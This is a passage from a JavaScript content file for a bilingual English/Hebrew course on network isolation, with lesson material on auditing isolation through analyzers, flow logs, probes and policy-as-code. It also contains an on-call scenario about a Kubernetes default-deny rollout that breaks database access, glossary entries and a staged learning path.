<p>שורת ה-<code>FAIL</code> הזו היא כל העניין: מישהו הוסיף policy שפתח את payments ל-marketing, וגילית את זה מבדיקה, לא מאירוע. מריצים באותו pipeline גם את המקבילה ברמת הענן (מסלולים ב-Reachability Analyzer או scopes ב-Network Access Analyzer), ומתריעים על REJECTs חדשים ב-flow logs לתוך subnets של data. עכשיו בידוד הוא תכונה ש<em>מודדים</em>, לא תכונה שמקווים לה.</p>`
        )
      }
    ],
    diagram: `   change (PR) --> [policy-as-code: conftest / checkov / kyverno] --X block bad rule
        |
     deploy --> [static analysis: Reachability / Network Access Analyzer / test-ip-flow]
        |
     nightly --> [probe matrix: allow rows must pass, deny rows must time out]
        |
     always  --> [flow logs + DNS logs: REJECTs into data subnets, new egress dests] --> alert
   isolation = measured continuously, not assumed`,
    handsOn: [
      { cmd: "aws ec2 create-network-insights-path --source <dev-eni> --destination <prod-db-eni> --protocol tcp --destination-port 5432", what: T("Define a path that must NOT exist, then start an analysis; NetworkPathFound must be false.", "להגדיר מסלול שאסור שיתקיים, ואז להתחיל ניתוח; NetworkPathFound חייב להיות false.") },
      { cmd: "az network watcher test-ip-flow -g rg-prod --vm vm-db-1 --direction Inbound --protocol TCP --local 10.30.2.4:1433 --remote 10.30.9.9:50000", what: T("Azure: ask which NSG rule decides a specific flow; expect Deny from an unexpected source.", "Azure: לשאול איזה חוק NSG מחליט על flow ספציפי; מצפים ל-Deny ממקור לא צפוי.") },
      { cmd: "conftest test plan.json -p policy/", what: T("Run network guardrails against a Terraform plan in CI, before anything reaches the cloud.", "להריץ מעקות רשת מול plan של Terraform ב-CI, לפני שמשהו מגיע לענן.") },
      { cmd: "./isolation-matrix.sh", what: T("Run the connectivity matrix: every allow row passes, every deny row times out, otherwise the job fails.", "להריץ את ה-connectivity matrix: כל שורת allow עוברת, כל שורת deny נגמרת ב-timeout, אחרת ה-job נכשל.") }
    ],
    mnemonic: T(
      "\"Math, probes, logs, gates\": analyzers prove what's possible, probes prove what works, flow logs prove what happened, policy-as-code stops what shouldn't merge.",
      "\"מתמטיקה, probes, לוגים, שערים\": analyzers מוכיחים מה אפשרי, probes מוכיחים מה עובד, flow logs מוכיחים מה קרה, ו-policy-as-code עוצר את מה שלא אמור להיכנס."
    ),
    pitfalls: [
      T("Testing only the allowed paths ('the app works'). Isolation is proven by the deny rows, the tests that must fail.", "לבדוק רק את המסלולים המותרים ('האפליקציה עובדת'). בידוד מוכיחים עם שורות ה-deny, הבדיקות שחייבות להיכשל."),
      T("Flow logs enabled but never queried. Without saved queries and alerts they are a storage bill, not a control.", "Flow logs מופעלים ואף אחד לא מתשאל אותם. בלי שאילתות שמורות והתראות הם חשבון אחסון, לא בקרה."),
      T("Running the audit once. Networks drift with every PR; the matrix and analyzers must run continuously.", "להריץ את ה-audit פעם אחת. רשתות זזות עם כל PR; ה-matrix וה-analyzers צריכים לרוץ כל הזמן."),
      T("Writing audit findings as settings ('SG too open') instead of paths. Owners can't judge the risk or the fix.", "לכתוב ממצאי audit בתור הגדרות ('ה-SG פתוח מדי') במקום בתור מסלולים. הבעלים לא יכולים להעריך את הסיכון או את התיקון.")
    ],
    interview: [
      {
        q: T("How do you prove to an auditor that dev cannot reach production databases?", "איך מוכיחים למבקר ש-dev לא יכול להגיע למסדי הנתונים של prod?"),
        a: T("Static: Network Access Analyzer scope 'any dev ENI to any prod data ENI' with zero findings, plus account separation and TGW route tables. Dynamic: scheduled probes from dev to prod DB endpoints that must time out, with results stored. Historical: flow logs showing no ACCEPTs from dev ranges into data subnets over the period. Preventive: policy-as-code in CI that blocks peering or broad CIDR rules. Four kinds of evidence, all continuous.", "סטטי: scope ב-Network Access Analyzer של 'כל ENI של dev לכל ENI של data ב-prod' עם אפס ממצאים, ועוד הפרדת accounts ו-route tables ב-TGW. דינמי: probes מתוזמנים מ-dev ל-endpoints של DB ב-prod שחייבים להיגמר ב-timeout, עם שמירת התוצאות. היסטורי: flow logs שמראים שאין ACCEPTs מטווחי dev לתוך subnets של data לאורך התקופה. מונע: policy-as-code ב-CI שחוסם peering או חוקי CIDR רחבים. ארבעה סוגי ראיות, כולם רציפים.")
      },
      {
        q: T("Reachability Analyzer says no path, but a probe connects. What do you check?", "Reachability Analyzer אומר שאין מסלול, אבל probe מצליח להתחבר. מה בודקים?"),
        a: T("Whether you analyzed the same source and destination (ENI vs a different replica, a NAT or proxy in between), whether the probe really ran where you think (VPN, a different account, a hostNetwork Pod), components the analyzer doesn't model (third-party appliances, on-prem routes, overlays inside the cluster), and DNS resolving to a different target than the analyzed ENI.", "האם ניתחת את אותו מקור ויעד (ENI מול replica אחר, NAT או proxy באמצע), האם ה-probe באמת רץ איפה שאתה חושב (VPN, account אחר, Pod עם hostNetwork), רכיבים שה-analyzer לא ממדל (appliances של צד שלישי, routes של on-prem, overlays בתוך ה-cluster), ו-DNS שמחזיר יעד אחר מה-ENI שניתחת.")
      }
    ],
    quiz: [
      {
        q: T("A flow log shows REJECT from 10.40.3.17 (dev range) to the prod DB on 5432. What does it mean?", "flow log מראה REJECT מ-10.40.3.17 (טווח של dev) ל-DB של prod על 5432. מה זה אומר?"),
        options: [T("Isolation failed", "הבידוד נכשל"), T("Isolation held, but something in dev is trying to reach prod: investigate why", "הבידוד החזיק, אבל משהו ב-dev מנסה להגיע ל-prod: צריך לחקור למה"), T("The DB is down", "ה-DB למטה"), T("Flow logs are misconfigured", "ה-flow logs מוגדרים לא נכון")],
        answer: 1,
        explain: T("REJECT means a wall stopped it. The interesting question is why the attempt exists: a misconfigured service or someone probing.", "REJECT אומר שקיר עצר את זה. השאלה המעניינת היא למה הניסיון קיים: שירות עם קונפיגורציה שגויה, או מישהו שמגשש.")
      },
      {
        q: T("Which tool answers 'find every path from the internet to anything outside public subnets' in AWS?", "איזה כלי עונה ב-AWS על 'תמצא כל מסלול מהאינטרנט לכל דבר מחוץ ל-subnets ציבוריים'?"),
        options: [T("VPC Flow Logs", "VPC Flow Logs"), T("Network Access Analyzer", "Network Access Analyzer"), T("CloudTrail", "CloudTrail"), T("nmap", "nmap")],
        answer: 1,
        explain: T("Network Access Analyzer evaluates all possible paths against a scope. Reachability Analyzer checks one source-destination path; flow logs show only traffic that happened.", "Network Access Analyzer בודק את כל המסלולים האפשריים מול scope. Reachability Analyzer בודק מסלול אחד בין מקור ליעד; flow logs מראים רק תעבורה שקרתה.")
      },
      {
        q: T("Your isolation CI job only checks that the allowed flows work. What's missing?", "ה-job של בדיקות הבידוד שלך ב-CI בודק רק שהזרימות המותרות עובדות. מה חסר?"),
        options: [T("Nothing", "כלום"), T("The deny rows: tests that must fail, which are what actually prove isolation", "שורות ה-deny: בדיקות שחייבות להיכשל, והן מה שבאמת מוכיח בידוד"), T("Load testing", "בדיקות עומס"), T("TLS certificate checks", "בדיקות של תעודות TLS")],
        answer: 1,
        explain: T("Allowed flows prove functionality. Only expected denials prove that the walls exist.", "זרימות מותרות מוכיחות פונקציונליות. רק דחיות צפויות מוכיחות שהקירות קיימים.")
      }
    ],
    related: ["pr-network-isolation-deep", "pr-tenant-isolation-deep", "net-isolation", "iso-0-map", "iso-7-egress"]
  });

  // ------------------------------------------------------------------ on-call scenario
  const c = (enL, heL, next, score, enF, heF) => ({ label: T(enL, heL), next, score, feedback: T(enF, heF) });
  INFRA.scenarios.push({
    id: "default-deny-db-outage",
    icon: "🧱",
    title: T("Default-deny rollout: checkout can't reach the database", "פריסת default deny: ה-checkout לא מגיע ל-DB"),
    start: "s1",
    steps: {
      s1: {
        text: T("14:10. Ten minutes ago the platform team merged 'network baseline v1' for the shop namespace (default-deny + allow-dns + allow-same-namespace). Now PagerDuty: checkout error rate 38%. Logs are full of database timeouts. Other namespaces are fine.",
                "14:10. לפני עשר דקות צוות הפלטפורמה עשה merge ל-'network baseline v1' עבור ה-namespace של shop (default deny, allow-dns, allow-same-namespace). עכשיו PagerDuty: אחוז השגיאות של checkout עומד על 38%. הלוגים מלאים ב-timeouts מול ה-DB. שאר ה-namespaces בסדר."),
        data: `$ kubectl logs -n shop deploy/checkout --since=5m | tail -3
ERROR db: dial tcp 10.20.64.15:5432: i/o timeout
ERROR db: dial tcp 10.20.64.15:5432: i/o timeout
WARN  pool exhausted, 0/20 connections healthy
$ kubectl get networkpolicy -n shop
NAME                   POD-SELECTOR   AGE
default-deny           <none>         11m
allow-dns              <none>         11m
allow-same-namespace   <none>         11m`,
        choices: [
          c("Check the policies against what checkout needs: where does 10.20.64.15 live?", "להשוות את ה-policies למה ש-checkout צריך: איפה יושב 10.20.64.15?", "s2", 15,
            "Good. The change is known and recent; confirm the mechanism before acting.",
            "טוב. השינוי ידוע וטרי; מאמתים את המנגנון לפני שפועלים."),
          c("Restart the checkout Pods to reset the connection pool", "לעשות restart ל-Pod-ים של checkout כדי לאפס את ה-connection pool", "s1b", -10,
            "New Pods are selected by the same policies. The pool will fail again immediately.",
            "Pod-ים חדשים נבחרים על ידי אותן policies. ה-pool ייכשל שוב מיד."),
          c("Open a ticket with the DB team: the database must be down", "לפתוח ticket לצוות ה-DB: ה-DB כנראה למטה", "s1b", -5,
            "Other namespaces reach the same DB fine, and a network change shipped 10 minutes ago. Look at the change first.",
            "Namespaces אחרים מגיעים לאותו DB בלי בעיה, ושינוי רשת יצא לפני 10 דקות. קודם מסתכלים על השינוי.")
        ]
      },
      s1b: {
        text: T("Five more minutes pass. Error rate 41%, no change. The DB team replies: 'DB healthy, CPU 12%, connections from other services normal'.",
                "עוד חמש דקות עוברות. אחוז השגיאות 41%, בלי שינוי. צוות ה-DB עונה: 'ה-DB תקין, CPU על 12%, חיבורים משירותים אחרים נורמליים'."),
        choices: [
          c("Look at the new policies and where the DB lives", "להסתכל על ה-policies החדשות ועל המיקום של ה-DB", "s2", 5,
            "Better late than never: the recent change is the prime suspect.",
            "עדיף מאוחר מאשר אף פעם: השינוי האחרון הוא החשוד המרכזי.")
        ]
      },
      s2: {
        text: T("10.20.64.15 is the RDS instance in the data subnet, outside the cluster. The baseline allows DNS and same-namespace traffic only. A probe with checkout's labels confirms it.",
                "10.20.64.15 הוא ה-RDS ב-subnet של ה-data, מחוץ ל-cluster. ה-baseline מרשה רק DNS ותעבורה בתוך ה-namespace. Probe עם ה-labels של checkout מאשר את זה."),
        data: `$ kubectl run probe -n shop --rm -it --restart=Never --labels=app=checkout \\
    --image=nicolaka/netshoot -- nc -zv -w 3 10.20.64.15 5432
nc: connect to 10.20.64.15 port 5432 (tcp) timed out
$ hubble observe -n shop --verdict DROPPED --last 2
shop/checkout-7f9c:48810 -> 10.20.64.15:5432  Policy denied DROPPED (TCP Flags: SYN)`,
        choices: [
          c("Mitigate now: delete the default-deny policy in shop (one-command rollback), then fix forward", "לטפל עכשיו: למחוק את ה-default-deny ב-shop (rollback בפקודה אחת), ואז לתקן קדימה", "s3", 15,
            "Right call during an outage: restore service first with the smallest, best-understood change.",
            "החלטה נכונה בזמן השבתה: קודם מחזירים את השירות עם השינוי הכי קטן והכי מובן."),
          c("Add an egress podSelector: app=rds rule", "להוסיף חוק egress עם podSelector: app=rds", "s2b", -10,
            "RDS is not a Pod and has no labels. That rule matches nothing.",
            "RDS הוא לא Pod ואין לו labels. החוק הזה לא תופס כלום."),
          c("Disable NetworkPolicy enforcement in the CNI cluster-wide", "לכבות את אכיפת ה-NetworkPolicy ב-CNI לכל ה-cluster", "s2b", -15,
            "That removes isolation from every namespace to fix one. Huge blast radius, and a risky CNI change during an incident.",
            "זה מוריד את הבידוד מכל ה-namespaces כדי לתקן אחד. Blast radius ענק, ושינוי מסוכן ב-CNI באמצע אירוע.")
        ]
      },
      s2b: {
        text: T("Nothing improves (or you just took down isolation for the whole cluster). The incident commander asks for the smallest safe change.",
                "שום דבר לא משתפר (או שהרגע הורדת את הבידוד לכל ה-cluster). מנהל האירוע מבקש את השינוי הבטוח הכי קטן."),
        choices: [
          c("Delete only shop's default-deny, restore service, then fix properly", "למחוק רק את ה-default-deny של shop, להחזיר את השירות, ואז לתקן כמו שצריך", "s3", 5,
            "Yes: scoped rollback of the exact change.",
            "כן: rollback ממוקד לשינוי המדויק.")
        ]
      },
      s3: {
        text: T("Service recovers within a minute of removing default-deny. Now fix forward so you can re-apply isolation. What's the right egress rule for checkout?",
                "השירות חוזר תוך דקה מהמחיקה של ה-default deny. עכשיו מתקנים קדימה כדי שאפשר יהיה להחיל שוב את הבידוד. מה חוק ה-egress הנכון ל-checkout?"),
        choices: [
          c("Egress ipBlock 10.20.64.0/22 (the data subnet) on TCP 5432, for app=checkout only", "Egress עם ipBlock ל-10.20.64.0/22 (ה-subnet של ה-data) על TCP 5432, רק ל-app=checkout", "s4", 15,
            "Correct: external targets need ipBlock, the subnet survives RDS failover IP changes, and it's scoped to one app and one port.",
            "נכון: יעדים חיצוניים צריכים ipBlock, ה-subnet שורד שינויי IP ב-failover של RDS, והחוק מוגבל לאפליקציה אחת ול-port אחד."),
          c("Egress to 0.0.0.0/0 on all ports for the namespace", "Egress ל-0.0.0.0/0 על כל ה-ports לכל ה-namespace", "s4b", -10,
            "That makes egress default-deny meaningless for shop.",
            "זה הופך את ה-default deny ל-egress ב-shop לחסר משמעות."),
          c("Egress ipBlock 10.20.64.15/32 on 5432", "Egress עם ipBlock ל-10.20.64.15/32 על 5432", "s4", 5,
            "Works today, but RDS failover to the standby changes the IP and the outage returns at 3 AM.",
            "עובד היום, אבל failover של RDS ל-standby משנה את ה-IP, וההשבתה חוזרת ב-3 בלילה.")
        ]
      },
      s4b: {
        text: T("Security review rejects the PR: 'this reopens all egress'. You're back to choosing the rule.",
                "ה-review של האבטחה דוחה את ה-PR: 'זה פותח מחדש את כל ה-egress'. חזרת לבחירת החוק."),
        choices: [
          c("Use the data subnet ipBlock on 5432 for app=checkout", "להשתמש ב-ipBlock של ה-subnet של ה-data על 5432 ל-app=checkout", "s4", 5,
            "Scoped and correct.",
            "ממוקד ונכון.")
        ]
      },
      s4: {
        text: T("The new policy is merged. How do you re-apply default-deny safely and stop this from repeating?",
                "ה-policy החדשה נכנסה. איך מחילים מחדש את ה-default deny בבטחה, ומונעים מזה לחזור?"),
        choices: [
          c("Watch Hubble for would-be drops with allow policies in place, add probe rows (checkout to RDS allow) to the isolation matrix in CI, then re-apply default-deny", "להסתכל ב-Hubble על drops שהיו קורים כשה-policies של ה-allow במקום, להוסיף שורות probe (checkout ל-RDS: allow) ל-isolation matrix ב-CI, ואז להחיל מחדש default deny", "win", 20,
            "That's the playbook: observe, encode the expectations as tests, then enforce.",
            "זה ה-playbook: לצפות, לקודד את הציפיות בתור בדיקות, ואז לאכוף."),
          c("Re-apply default-deny right away, it should be fine now", "להחיל מחדש default deny מיד, עכשיו זה אמור להיות בסדר", "lose", -10,
            "Checkout also calls Stripe and the Redis cache, which nobody listed. The second outage of the day starts 2 minutes later.",
            "Checkout קורא גם ל-Stripe ול-Redis, ואף אחד לא רשם אותם. ההשבתה השנייה של היום מתחילה 2 דקות אחר כך.")
        ]
      },
      win: { text: T("Isolation is back, every dependency is an explicit, tested allow, and the next baseline rollout starts with a week of flow logs. Postmortem action: generate per-namespace dependency lists from Hubble before any default-deny.",
                     "הבידוד חזר, כל dependency הוא allow מפורש ובדוק, ופריסת ה-baseline הבאה מתחילה עם שבוע של flow logs. משימה מה-postmortem: לייצר רשימות dependencies לכל namespace מתוך Hubble לפני כל default deny."), end: "win" },
      lose: { text: T("Second outage. The lesson: a default-deny is only safe when every real flow is known and covered by a test; observe first, enforce second.",
                      "השבתה שנייה. השיעור: default deny בטוח רק כשכל זרימה אמיתית ידועה ומכוסה בבדיקה; קודם צופים, אחר כך אוכפים."), end: "lose" }
    },
    lessons: ["iso-4-k8s-networkpolicy", "iso-8-prove-it", "k8s-namespaces-rbac"]
  });

  // ------------------------------------------------------------------ glossary
  INFRA.glossary.push(
    { term: "Connectivity matrix", track: "networking", def: T("A table of intended flows (from, to, port, allow/deny) that becomes an automated test suite for isolation.", "טבלה של הזרימות המתוכננות (מאיפה, לאן, port, allow או deny) שהופכת לחבילת בדיקות אוטומטית לבידוד."), lesson: "iso-8-prove-it" },
    { term: "Private VLAN", track: "networking", def: T("Splits one VLAN into isolated and community ports that can only talk to a promiscuous port (the gateway), not to each other.", "מחלק VLAN אחד ל-ports מבודדים ו-community, שיכולים לדבר רק עם port מסוג promiscuous (ה-gateway), לא זה עם זה."), lesson: "iso-1-l2" },
    { term: "VXLAN", track: "networking", def: T("Overlay that wraps L2 frames in UDP (port 4789, Linux default 8472) with a 24-bit VNI, about 16M segments. Not encrypted.", "Overlay שעוטף frames של L2 ב-UDP (port 4789, וב-Linux ברירת המחדל 8472) עם VNI של 24 bits, בערך 16 מיליון סגמנטים. לא מוצפן."), lesson: "iso-1-l2" },
    { term: "Private endpoint", track: "networking", def: T("A network interface with a private IP in your subnet that maps to one managed resource, so you can disable its public access.", "ממשק רשת עם IP פרטי ב-subnet שלך, שממופה למשאב מנוהל אחד, כך שאפשר לכבות את הגישה הציבורית אליו."), lesson: "iso-5-private-access" },
    { term: "Private Service Connect", track: "networking", aliases: ["PSC"], def: T("GCP's private endpoints: an internal IP in your VPC for Google APIs or a producer's service.", "ה-private endpoints של GCP: IP פנימי ב-VPC שלך ל-Google APIs או לשירות של ספק."), lesson: "iso-5-private-access" },
    { term: "SPIFFE ID", track: "networking", def: T("A workload identity URI like spiffe://cluster.local/ns/checkout/sa/api, carried in short-lived mTLS certificates.", "URI של זהות workload כמו spiffe://cluster.local/ns/checkout/sa/api, שנמצא בתעודות mTLS קצרות-חיים."), lesson: "iso-6-l7-and-identity" },
    { term: "DNS firewall", track: "networking", def: T("A resolver-level filter that allows, blocks or alerts on DNS queries by domain, against malware and DNS exfiltration.", "סינון ברמת ה-resolver שמאפשר, חוסם או מתריע על שאילתות DNS לפי domain, נגד malware והוצאת data דרך DNS."), lesson: "iso-7-egress" },
    { term: "Egress allowlist", track: "networking", def: T("A default-deny outbound policy that permits only named destinations (FQDNs), usually at an egress firewall or proxy.", "Policy יוצא של default deny שמרשה רק יעדים בשם (FQDNs), בדרך כלל ב-egress firewall או ב-proxy."), lesson: "iso-7-egress" },
    { term: "Reachability Analyzer", track: "networking", def: T("AWS tool that computes from config whether a network path exists between two resources, and which component blocks it.", "כלי של AWS שמחשב מתוך הקונפיגורציה אם קיים מסלול רשת בין שני משאבים, ואיזה רכיב חוסם אותו."), lesson: "iso-8-prove-it" }
  );

  // ------------------------------------------------------------------ official sources
    // ------------------------------------------------------------------ learning path
  const s = (lesson, en, he) => ({ lesson, why: T(en, he) });
  const st = (tEn, tHe, iEn, iHe, steps) => ({ title: T(tEn, tHe), intro: T(iEn, iHe), steps });
  INFRA.paths.push({
    id: "network-isolation-steps", icon: "🧱", color: "#c4262e",
    title: T("Network isolation, layer by layer", "בידוד רשת, שכבה אחרי שכבה"),
    blurb: T(
      "Design and prove isolation at every layer: VLANs, subnets and routes, firewalls, Kubernetes NetworkPolicy, private endpoints, mTLS and identity, egress control, and continuous tests that show each wall really blocks.",
      "לתכנן ולהוכיח בידוד בכל שכבה: VLANs, subnets ו-routes, firewalls, NetworkPolicy ב-Kubernetes, private endpoints, mTLS וזהות, בקרת egress, ובדיקות רציפות שמראות שכל קיר באמת חוסם."
    ),
    audience: T(
      "Engineers who know what an IP, a port and a Pod are, and need to lock down a real cloud or Kubernetes environment (or explain how in an interview).",
      "מהנדסים שיודעים מה זה IP, port ו-Pod, וצריכים לנעול סביבת ענן או Kubernetes אמיתית (או להסביר איך עושים את זה בראיון)."
    ),
    stages: [
      st("Stage 1 · The ground floor", "שלב 1 · קומת הקרקע",
        "Isolation decisions are made on layers, addresses and routes. Make sure the basics are solid, then draw the map the whole series follows.",
        "החלטות בידוד מתקבלות לפי שכבות, כתובות ו-routes. קודם מוודאים שהבסיס יציב, ואז משרטטים את המפה שכל הסדרה הולכת לפיה.",
        [
          s("net-osi-tcpip", "Every wall in this path lives at a specific layer; you need the layer cake first.", "כל קיר במסלול הזה יושב בשכבה מסוימת; קודם צריך את עוגת השכבות."),
          s("net-ip-cidr", "Subnets, ipBlocks and allowlists are all CIDR math.", "Subnets, ipBlocks ו-allowlists הם כולם חשבון של CIDR."),
          s("net-vpc", "The cloud network you will be cutting into zones.", "רשת הענן שאתה הולך לחתוך לאזורים."),
          s("iso-0-map", "The map: blast radius, the layers, default deny, and how each step is proven.", "המפה: blast radius, השכבות, default deny, ואיך מוכיחים כל שלב."),
          s("net-isolation", "A compact overview of segmentation and zero trust to anchor the details that follow.", "סקירה תמציתית של segmentation ו-zero trust, שמעגנת את הפרטים שיבואו.")
        ]),
      st("Stage 2 · Walls in the network", "שלב 2 · קירות ברשת",
        "Go up the stack one layer at a time: who shares a broadcast domain, who has a route, and which ports are open between tiers.",
        "עולים במחסנית שכבה אחרי שכבה: מי חולק broadcast domain, למי יש route, ואילו ports פתוחים בין השכבות.",
        [
          s("iso-1-l2", "Start at the bottom: neighbors at L2 bypass every firewall above them.", "מתחילים מלמטה: שכנים ב-L2 עוקפים כל firewall שמעליהם."),
          s("iso-2-l3-subnets-routing", "No route, no reach: the cheapest and strongest wall.", "אין route, אין גישה: הקיר הזול והחזק ביותר."),
          s("net-firewalls", "Refresh SGs, NACLs and WAF basics before going deep on L4.", "ריענון של SGs, NACLs ו-WAF לפני שצוללים ל-L4."),
          s("iso-3-l4-firewalls", "Ports and connection state between tiers, in the cloud and on the host.", "Ports ומצב חיבור בין שכבות, בענן ועל המכונה."),
          s("net-nat-conntrack", "Stateful firewalls and NAT both rely on conntrack; understand the table behind them.", "Firewalls שהם stateful ו-NAT מסתמכים שניהם על conntrack; כדאי להבין את הטבלה שמאחוריהם.")
        ]),
      st("Stage 3 · Inside the cluster", "שלב 3 · בתוך ה-cluster",
        "Kubernetes flattens the network again: every Pod can reach every Pod. Rebuild the walls with namespaces and NetworkPolicy.",
        "Kubernetes משטח שוב את הרשת: כל Pod מגיע לכל Pod. בונים מחדש את הקירות עם namespaces ו-NetworkPolicy.",
        [
          s("k8s-networking-cni", "How Pod traffic really flows and which CNI enforces policy.", "איך תעבורת Pod-ים באמת זורמת, ואיזה CNI אוכף policy."),
          s("k8s-namespaces-rbac", "Namespaces are the unit your policies are written around.", "Namespaces הם היחידה שסביבה כותבים את ה-policies."),
          s("iso-4-k8s-networkpolicy", "Default-deny per namespace, the DNS gotcha, and Cilium L7/FQDN rules.", "Default deny לכל namespace, המלכודת של DNS, וחוקי L7 ו-FQDN של Cilium."),
          s("plan-environments-namespaces", "Step back and see how accounts, clusters and namespaces form the isolation layout.", "צעד אחורה, לראות איך accounts, clusters ו-namespaces יוצרים את מבנה הבידוד.")
        ]),
      st("Stage 4 · Private paths and controlled exits", "שלב 4 · מסלולים פרטיים ויציאות מבוקרות",
        "Your isolated workloads still need cloud services and a few internet APIs. Give them private paths, and make every exit named and logged.",
        "ה-workloads המבודדים שלך עדיין צריכים שירותי ענן וכמה APIs באינטרנט. נותנים להם מסלולים פרטיים, וכל יציאה מקבלת שם ולוג.",
        [
          s("iso-5-private-access", "Reach PaaS without the internet, then close its public door.", "להגיע ל-PaaS בלי אינטרנט, ואז לסגור לו את הדלת הציבורית."),
          s("net-dns", "Private endpoints and DNS firewalls both live or die by DNS.", "גם private endpoints וגם DNS firewalls תלויים לגמרי ב-DNS."),
          s("iso-7-egress", "Allowlisted exits, DNS filtering and the metadata endpoint close the attacker's way out.", "יציאות עם allowlist, סינון DNS וה-metadata endpoint סוגרים לתוקף את הדרך החוצה.")
        ]),
      st("Stage 5 · Identity on every call", "שלב 5 · זהות בכל קריאה",
        "Addresses can't tell a good caller from a compromised one on the same subnet. Add L7 policy on cryptographic identity.",
        "כתובות לא יודעות להבדיל בין caller טוב לפרוץ באותו subnet. מוסיפים policy של L7 על זהות קריפטוגרפית.",
        [
          s("iso-6-l7-and-identity", "WAF and gateway at the edge, mTLS and AuthorizationPolicy inside, IAP for humans.", "WAF ו-gateway בקצה, mTLS ו-AuthorizationPolicy בפנים, IAP לבני אדם."),
          s("istio-in-production", "Run the mesh that enforces those policies without breaking traffic.", "להריץ את ה-mesh שאוכף את ה-policies האלה בלי לשבור תעבורה."),
          s("staff-zero-trust-secrets", "Workload identity and secrets at scale complete the zero-trust picture.", "זהות workload ו-secrets בקנה מידה גדול משלימים את התמונה של zero trust.")
        ]),
      st("Stage 6 · Prove it and own it", "שלב 6 · להוכיח ולהחזיק",
        "Walls drift. Turn the whole design into continuous evidence, then see how principal engineers reason about isolation end to end.",
        "קירות זזים. הופכים את כל התכנון לראיות רציפות, ואז רואים איך principal engineers חושבים על בידוד מקצה לקצה.",
        [
          s("iso-8-prove-it", "Analyzers, flow logs, probes and policy-as-code: isolation you can measure.", "Analyzers, flow logs, probes ו-policy-as-code: בידוד שאפשר למדוד."),
          s("pr-network-isolation-deep", "The principal-level synthesis of every layer you've built.", "הסיכום ברמת principal של כל השכבות שבנית."),
          s("pr-tenant-isolation-deep", "Apply the same thinking to tenants inside one product, beyond the network.", "להחיל את אותה חשיבה על tenants בתוך מוצר אחד, מעבר לרשת.")
        ])
    ]
  });
})();
